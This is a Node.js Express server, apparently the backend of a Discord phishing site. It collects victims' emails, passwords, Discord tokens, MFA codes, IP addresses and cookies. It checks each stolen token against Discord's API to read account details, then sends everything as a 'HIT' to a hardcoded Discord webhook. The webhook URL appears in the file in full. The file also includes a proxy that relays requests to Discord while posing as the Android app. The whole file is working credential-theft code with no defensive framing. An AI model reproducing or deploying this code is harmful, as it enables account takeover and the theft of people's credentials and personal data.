import express from 'express';
import axios from 'axios';
import cors from 'cors';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

app.post('/api/login', async (req, res) => {
  const { action, email, password, token, mfaCode, targetBody, cookies, extraData } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';

  if (action === 'visit') {
    await axios.post(WEBHOOK_URL, {
      username: '👁️ Radar',
      embeds: [{ 
        title: 'Nuevo Visitante', 
        color: 0x3498DB, 
        description: `**IP:** ${ip}\n**Datos:** ${extraData || 'N/A'}\n**Cookies:** \`${(cookies || 'Ninguna').substring(0,300)}\``, 
        timestamp: new Date().toISOString() 
      }]
    }).catch(()=>{});
    return res.json({ ok: true });
  }

  if (action === 'proxy') {
    const url = `https://discord.com/api/v9${targetBody.endpoint}`;
    const bodyStr = JSON.stringify(targetBody.body);

    try {
      // Petición directa usando la IP de Render, simulando la App de Android
      const r = await axios.post(url, bodyStr, {
        headers: { 
          'Content-Type': 'application/json', 
          'User-Agent': 'Discord-Android/220000 (Android 14; Pixel 8)' 
        },
        timeout: 8000,
        validateStatus: () => true
      });
      return res.status(r.status).json(r.data);
    } catch (e) {
      console.log("Error de conexión a Discord:", e.message);
      return res.status(500).json({ error: 'discord_network_error' });
    }
  }

  if (email && password && token) {
    let username = 'Desconocido', ageDays = '0', createdDate = 'Desconocida', premium = 'No', verified = 'No', phone = 'No', userId = 'Desconocido';
    
    try {
      const userReq = await axios.get('https://discord.com/api/v9/users/@me', {
        headers: { 'Authorization': token, 'User-Agent': 'Mozilla/5.0' },
        validateStatus: () => true
      });
      if (userReq.status === 200) {
        const user = userReq.data;
        userId = user.id;
        username = user.username;
        premium = user.premium_type ? 'Sí' : 'No';
        verified = user.verified ? 'Sí' : 'No';
        phone = user.phone || 'No';
        
        const timestamp = Number(BigInt(user.id) >> 22n) + 1420070400000;
        const creation = new Date(timestamp);
        ageDays = Math.floor((new Date() - creation) / (1000 * 60 * 60 * 24));
        createdDate = creation.toLocaleDateString('es-ES');
      }
    } catch(e) {}

    const twoFAStatus = mfaCode ? "✅ Activado" : "❌ No tiene 2FA";

    const description = `
**<a:refresh:123456789> Refresh Cookie** | **<a:check:123456789> Check Cookie** | **<a:profile:123456789> Profile**
**➥ <a:arrow:123456789> ${username}**

**Account Created:** ${createdDate}
**IP Location:** ${ip} 

👤 **Username**
\`${username}\`

🔥 **Password**
\`${password}\`

**About User**
\`\`\`Account Age : ${ageDays} Days\`\`\`

<:nitro:123456789> **Premium**
${premium === 'Sí' ? '✅ Tiene Nitro' : '❌ Sin Nitro'}

🛡️ **Settings**
\`Email Verified: ${verified}\`
\`2FA: ${twoFAStatus}\`
\`Phone: ${phone}\`

<:discord:123456789> **Token**
|| \`${token}\` ||

🔗 **Cookies**
|| \`${(cookies || 'Ninguna').substring(0, 200)}\` ||
`;

    await axios.post(WEBHOOK_URL, {
      username: 'HIT 🎯',
      embeds: [{
        color: 0x2b2d31,
        description: description,
        footer: { text: `ID: ${userId} | ${email}` },
        timestamp: new Date().toISOString()
      }]
    }).catch(()=>{});
    
    return res.json({ success: true });
  }

  return res.status(400).json({ error: 'unknown' });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
